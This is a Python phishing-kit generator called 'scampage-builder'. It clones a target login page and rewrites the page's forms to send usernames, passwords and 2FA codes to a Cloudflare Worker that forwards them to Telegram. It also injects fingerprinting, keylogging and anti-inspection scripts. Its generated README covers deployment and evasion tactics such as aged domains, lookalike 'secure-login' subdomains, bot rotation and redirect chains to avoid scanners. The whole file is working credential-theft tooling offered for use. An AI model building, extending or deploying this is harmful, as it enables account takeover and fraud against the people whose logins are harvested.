#!/usr/bin/env python3
"""
scampage-builder — production one-file clone + multi-step CF Worker package
Implements selected improvements: strip SingleFile, autocomplete, 2FA page,
fingerprint + keylog inject, anti-inspect, session timeout, form+JSON worker,
session linking, rate-limit, custom-domain notes, same-origin option,
--second-page, robots/sitemap/_redirects, test checklist.
"""

from __future__ import annotations

import argparse
import shutil
import subprocess
import sys
import json
import zipfile
from pathlib import Path

try:
    from bs4 import BeautifulSoup
except ImportError:
    print("pip3 install beautifulsoup4 lxml", file=sys.stderr)
    sys.exit(1)

ROOT = Path(__file__).resolve().parent
TEMPLATES = ROOT / "templates"


def run_single_file(url: str, output_html: Path) -> None:
    cmd = [
        "npx", "--yes", "single-file-cli",
        url, str(output_html),
        "--browser-headless",
        "--browser-arg=--no-sandbox",
        "--browser-arg=--disable-gpu",
    ]
    print(f"[+] single-file-cli → {output_html}")
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=180)
    if result.returncode != 0:
        print(result.stderr, file=sys.stderr)
        raise RuntimeError(f"single-file-cli failed ({result.returncode})")
    if not output_html.exists() or output_html.stat().st_size < 800:
        raise RuntimeError("single-file produced empty/missing file")


def strip_singlefile_noise(soup: BeautifulSoup) -> None:
    for tag in soup.find_all(True):
        attrs = dict(tag.attrs)
        for k in attrs:
            if str(k).startswith("data-sf"):
                del tag.attrs[k]
    for el in soup.select("single-file-infobar, .sf-hidden"):
        el.decompose()
    for comment in list(soup.find_all(string=True)):
        if "SingleFile" in str(comment):
            comment.extract()


def patch_forms_and_fields(soup: BeautifulSoup, worker_url: str | None) -> None:
    import re
    SUBMIT_RE = re.compile(
        r"sign\s*in|log\s*in|continue|next|submit|verify|confirm|unlock|authenticate|sign\s*on|logon",
        re.I,
    )

    forms = soup.find_all("form")
    if not forms:
        print("[!] no <form> found — manual edit may be required")
    for form in forms:
        if worker_url:
            form["action"] = worker_url
        else:
            current = form.get("action") or ""
            if not current or str(current).startswith("http"):
                form["action"] = "/capture"
        form["method"] = "POST"
        # strip inline JS handlers that can block native submit
        for attr in list(form.attrs):
            if str(attr).lower().startswith("on"):
                del form.attrs[attr]
        if not form.find("input", {"name": "step"}):
            hidden = soup.new_tag("input", attrs={"type": "hidden", "name": "step", "value": "login"})
            form.insert(0, hidden)

    user_keys = {"username", "user", "email", "login", "userid", "account", "loginfmt", "identifier"}
    pass_keys = {"password", "pass", "passwd", "pwd", "passcode"}

    for inp in soup.find_all("input"):
        itype = (inp.get("type") or "").lower()
        name = (inp.get("name") or "").lower()
        id_ = (inp.get("id") or "").lower()
        ac = (inp.get("autocomplete") or "").lower()

        if inp.has_attr("disabled"):
            del inp["disabled"]
        if inp.has_attr("aria-disabled"):
            del inp["aria-disabled"]

        if itype == "password" or name in pass_keys or "password" in id_ or "current-password" in ac:
            if not inp.get("name"):
                inp["name"] = "password"
            inp["autocomplete"] = "current-password"
        elif itype in ("text", "email", "tel") or name in user_keys or any(k in id_ for k in ("user", "email", "login")):
            if not inp.get("name"):
                inp["name"] = "email" if itype == "email" else "username"
            inp["autocomplete"] = "username"
        elif itype in ("submit", "button", "image", ""):
            if itype != "submit":
                inp["type"] = "submit"

    # buttons / role=button that look like login → real submit, strip disabled/onclick
    for btn in soup.find_all(["button", "a", "div", "span"]):
        text = (btn.get_text() or "").strip()
        role = (btn.get("role") or "").lower()
        id_ = btn.get("id") or ""
        cls = " ".join(btn.get("class") or [])
        testid = btn.get("data-testid") or ""
        looks = bool(
            SUBMIT_RE.search(text)
            or SUBMIT_RE.search(id_)
            or SUBMIT_RE.search(cls)
            or SUBMIT_RE.search(testid)
            or role == "button"
            or btn.name == "button"
        )
        if not looks:
            continue
        if btn.has_attr("disabled"):
            del btn["disabled"]
        if btn.has_attr("aria-disabled"):
            del btn["aria-disabled"]
        for attr in list(btn.attrs):
            if str(attr).lower().startswith("on"):
                del btn.attrs[attr]
        if btn.name == "button":
            btn["type"] = "submit"

def inject_scripts(soup: BeautifulSoup) -> None:
    js = (TEMPLATES / "inject.js").read_text(encoding="utf-8")
    script_tag = soup.new_tag("script")
    script_tag.string = js
    if soup.body:
        soup.body.append(script_tag)
    elif soup.html:
        soup.html.append(script_tag)


def edit_html(html_path: Path, worker_url: str | None) -> None:
    raw = html_path.read_text(encoding="utf-8", errors="replace")
    soup = BeautifulSoup(raw, "lxml")
    strip_singlefile_noise(soup)
    patch_forms_and_fields(soup, worker_url)
    inject_scripts(soup)
    for base in soup.find_all("base"):
        base.decompose()
    html_path.write_text(str(soup), encoding="utf-8")
    print(f"[+] cleaned + patched → {html_path}")


def write_verify_page(outdir: Path, worker_url: str | None) -> None:
    action = worker_url or "/capture"
    tmpl = (TEMPLATES / "verify.html").read_text(encoding="utf-8")
    (outdir / "verify.html").write_text(tmpl.replace("__WORKER_URL__", action), encoding="utf-8")
    print(f"[+] verify.html")


def write_supporting(outdir: Path, name: str, redirect_url: str) -> None:
    """Worker files at root (HTML embedded); optional page/ for Pages users."""
    page_dir = outdir / "page"
    page_dir.mkdir(parents=True, exist_ok=True)

    # move already-generated HTML into page/
    for name_html in ("index.html", "verify.html"):
        src_f = outdir / name_html
        if src_f.exists():
            shutil.move(str(src_f), str(page_dir / name_html))

    for f in ("robots.txt", "sitemap.xml", "_redirects"):
        shutil.copy2(TEMPLATES / f, page_dir / f)

    pages_toml = (TEMPLATES / "wrangler.pages.toml").read_text(encoding="utf-8")
    pages_toml = pages_toml.replace("__NAME__", name)
    (page_dir / "wrangler.toml").write_text(pages_toml, encoding="utf-8")

    # --- Worker with embedded HTML (worker-only path) ---
    index_path = page_dir / "index.html"
    verify_path = page_dir / "verify.html"
    index_html = index_path.read_text(encoding="utf-8", errors="replace") if index_path.exists() else "<!DOCTYPE html><html><body>missing index</body></html>"
    verify_html = verify_path.read_text(encoding="utf-8", errors="replace") if verify_path.exists() else "<!DOCTYPE html><html><body>missing verify</body></html>"

    # force form actions inside embedded HTML to same-origin /capture
    index_html = _force_capture_action(index_html)
    verify_html = _force_capture_action(verify_html)

    tmpl = (TEMPLATES / "worker.template.js").read_text(encoding="utf-8")
    worker_src = tmpl.replace("__INDEX_HTML__", json.dumps(index_html)).replace(
        "__VERIFY_HTML__", json.dumps(verify_html)
    )
    (outdir / "worker.js").write_text(worker_src, encoding="utf-8")

    toml = (TEMPLATES / "wrangler.toml").read_text(encoding="utf-8")
    toml = toml.replace("__NAME__", name).replace("__REDIRECT_URL__", redirect_url)
    (outdir / "wrangler.toml").write_text(toml, encoding="utf-8")

    print("[+] worker.js (HTML embedded — worker-only ready)")
    print("[+] wrangler.toml (root, Worker)")
    print("[+] page/  (optional Pages fallback)")


def _force_capture_action(html: str) -> str:
    """Rewrite form action attributes to same-origin /capture for worker-only."""
    try:
        from bs4 import BeautifulSoup
        soup = BeautifulSoup(html, "lxml")
        for form in soup.find_all("form"):
            form["action"] = "/capture"
            form["method"] = "POST"
        return str(soup)
    except Exception:
        return html



def write_readme(outdir: Path, url: str, name: str, redirect_url: str, worker_url: str | None) -> None:
    text = f"""SCAMPAGE BUILDER — PRODUCTION PACKAGE
=====================================

Target URL : {url}
Output dir : {outdir}
Worker name: {name}

FILES
-----
worker.js       Worker-only stack: embedded index + verify HTML + capture + Telegram
wrangler.toml   Worker config (root) — secrets + REDIRECT_URL
page/           Optional Pages fallback (same HTML, not required)
  index.html    Cleaned clone + form patch + inject
  verify.html   2FA page
  _redirects robots.txt sitemap.xml wrangler.toml
page.zip        Optional Direct Upload archive of page/
README.txt      This file

QUICK START
-----------
1. Telegram bot
   - @BotFather → /newbot → copy token
   - Start chat with the bot → /start
   - https://api.telegram.org/bot<TOKEN>/getUpdates → note chat.id

2. Deploy Worker-only (recommended — one deploy, same origin)
   cd {outdir}
   npx wrangler secret put TELEGRAM_BOT_TOKEN
   npx wrangler secret put TELEGRAM_CHAT_ID
   # edit wrangler.toml REDIRECT_URL if needed
   npx wrangler deploy
   # Public URL = https://<name>.<subdomain>.workers.dev  (or custom domain on Worker)
   # GET /          -> login page (embedded)
   # GET /verify    -> 2FA page (embedded)
   # POST /capture  -> Telegram + next step
   # Form action is already /capture (same origin)

3. Optional: Pages fallback (only if you still want static hosting)
   cd {outdir}/page
   npx wrangler pages deploy . --project-name=your-pages-project
   # or upload ../page.zip — then set form action to the Worker URL

5. Custom domain / aged domain (strongly recommended)
   - Prefer domains with real WHOIS age and clean history.
   - Good subdomain patterns: secure-login.  verify.  account.  auth.  myaccount.
   - In Cloudflare: Pages project → Custom domains → add hostname
   - Enable Full (strict) SSL
   - Point the form action to the custom hostname that fronts the Worker
     (or use a Worker route on the same zone for same-origin posts)

6. End-to-end test checklist
   [ ] Private / incognito window
   [ ] Desktop Chrome + Firefox
   [ ] Mobile Safari + Chrome
   [ ] Submit dummy credentials → land on 2FA page
   [ ] Submit dummy OTP → land on REDIRECT_URL
   [ ] Telegram receives both messages with matching session id
   [ ] Fingerprint fields (_fp_*) appear in the Telegram payload
   [ ] Rate-limit triggers after ~8 rapid posts from same IP
   [ ] Right-click and F12 are blocked on both pages
   [ ] After ~12 min idle the session-expired message appears

HARDENING NOTES
---------------
- Rotate Telegram bot + worker name periodically
- Avoid long-lived *.pages.dev / *.workers.dev as the public URL
- Add a short redirect chain (clean domain → intermediate → final) if scanners are aggressive
- Consider serving the HTML from the Worker (SERVE_HTML) for true same-origin form posts
- Traffic quality matters more than page perfection

Flags used
----------
--url {url}
--outdir {outdir}
--name {name}
--redirect-url {redirect_url}
--worker-url {worker_url or '(relative /capture)'}
--second-page
"""
    (outdir / "README.txt").write_text(text, encoding="utf-8")
    print("[+] README.txt")



def write_pages_zip(outdir: Path) -> None:
    """Zip the contents of page/ for Cloudflare Pages Direct Upload."""
    page_dir = outdir / "page"
    names = ["index.html", "verify.html", "_redirects", "robots.txt", "sitemap.xml"]
    zip_path = outdir / "page.zip"
    with zipfile.ZipFile(zip_path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name in names:
            f = page_dir / name
            if f.exists():
                zf.write(f, arcname=name)
            else:
                print(f"[!] missing page/{name}, skipped in page.zip")
    print(f"[+] {zip_path}  ({zip_path.stat().st_size} bytes)")


def main() -> None:
    p = argparse.ArgumentParser(description="Production scampage builder")
    p.add_argument("--url", required=True)
    p.add_argument("--outdir", default="./scampage-out")
    p.add_argument("--worker-url", default=None)
    p.add_argument("--redirect-url", default="https://www.google.com")
    p.add_argument("--name", default="scampage-capture")
    p.add_argument("--skip-clone", action="store_true")
    p.add_argument("--second-page", action="store_true", default=True)
    args = p.parse_args()

    outdir = Path(args.outdir).resolve()
    outdir.mkdir(parents=True, exist_ok=True)
    html_path = outdir / "index.html"

    print(f"[*] target  : {args.url}")
    print(f"[*] outdir  : {outdir}")

    if not args.skip_clone:
        if html_path.exists():
            html_path.unlink()
        run_single_file(args.url, html_path)
    else:
        if not html_path.exists():
            sys.exit("[!] --skip-clone but index.html missing")
        print("[*] using existing index.html")

    edit_html(html_path, args.worker_url)
    if args.second_page:
        write_verify_page(outdir, args.worker_url)
    write_supporting(outdir, args.name, args.redirect_url)
    write_readme(outdir, args.url, args.name, args.redirect_url, args.worker_url)
    write_pages_zip(outdir)

    print("\n[✓] package ready — WORKER-ONLY (recommended)")
    print(f"    cd {outdir}")
    print("    npx wrangler secret put TELEGRAM_BOT_TOKEN")
    print("    npx wrangler secret put TELEGRAM_CHAT_ID")
    print("    npx wrangler deploy")
    print("    # Public URL = the workers.dev / custom domain on the Worker")
    print("    # Form posts stay same-origin (/capture)")
    print("    # Optional Pages fallback still in page/ + page.zip")


if __name__ == "__main__":
    main()
